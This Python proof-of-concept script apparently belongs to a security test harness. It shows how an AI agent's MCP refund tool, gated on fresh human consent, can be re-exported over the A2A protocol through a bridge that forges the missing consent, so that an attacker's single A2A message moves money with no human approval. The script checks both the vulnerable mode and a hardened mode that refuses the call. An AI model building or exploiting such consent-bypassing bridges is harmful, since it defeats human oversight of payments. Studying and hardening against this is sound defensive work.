"""
N1 -- Cross-Protocol Capability Meet-Gate Erosion (CMGE)

Threat: a capability that is 2-of-2 gated in MCP (scope AND fresh human consent)
is re-exported over A2A, a protocol that cannot carry the human-consent bound.
The bridge forges the missing bound to stay headless, collapsing the meet gate
to scope-only. An attacker who can merely *talk A2A to the agent* moves money
with no human ever approving the amount.

Proof is a measured invariant, not a 200 OK:
    human-channel consents collected per refund  -- must be >= 1, erodes to 0.

Attacker model: a peer that can send one A2A message to the ops agent. It holds
NO human, NO elicitation secret, NO consent token. It never touches MCP directly.
"""
from __future__ import annotations

from target import mode, finance_mcp
from target.bridge import RefundBridge
from attacks._poc import Check, run


def attacker_a2a_refund(order: str, amount: float) -> dict:
    """Everything the attacker can do: invoke the A2A skill. No consent token."""
    bridge = RefundBridge()
    return bridge.invoke_skill(order=order, amount=amount,
                               human_consent_token=None)


def main() -> bool:
    c = Check("N1", "Cross-Protocol Capability Meet-Gate Erosion")

    # ---- VULN: the meet gate erodes at the A2A seam ----------------------
    mode.set_mode("vuln")
    finance_mcp.reset()
    res = attacker_a2a_refund("ORD-9000", 5000.0)
    moved = any(r["order"] == "ORD-9000" for r in finance_mcp.REFUND_LEDGER)
    humans = finance_mcp.human_consent_count()
    c.expect("vuln: attacker A2A call moves money", moved and res.get("ok"),
             res.get("result", res.get("reason", "")))
    c.expect("vuln: ZERO human consents backed the refund", humans == 0,
             f"human_consent_count={humans}")
    c.expect("vuln: scope bound alone was sufficient (gate collapsed 2->1)",
             moved and humans == 0)

    # ---- HARDENED: bound-preserving projection fails closed --------------
    mode.set_mode("hardened")
    finance_mcp.reset()
    res_h = attacker_a2a_refund("ORD-9001", 5000.0)
    moved_h = any(r["order"] == "ORD-9001" for r in finance_mcp.REFUND_LEDGER)
    c.expect("hardened: identical attacker call is refused", not moved_h and not res_h.get("ok"),
             res_h.get("reason", ""))
    c.expect("hardened: still zero money moved without a human",
             len(finance_mcp.REFUND_LEDGER) == 0)

    # ---- HARDENED: the legitimate human path still works -----------------
    # A real out-of-band human-channel elicitation mints a valid consent token,
    # which the bound-preserving bridge honours. Capability remains usable.
    finance_mcp.reset()
    token = finance_mcp.elicit_consent("ORD-9002", 250.0,
                                       human_approved=True, channel="human")
    bridge = RefundBridge()
    res_legit = bridge.invoke_skill(order="ORD-9002", amount=250.0,
                                    human_consent_token=token)
    c.expect("hardened: genuine human-approved refund DOES go through",
             res_legit.get("ok") and finance_mcp.human_consent_count() == 1,
             res_legit.get("result", res_legit.get("reason", "")))

    return c.report()


if __name__ == "__main__":
    run(main)
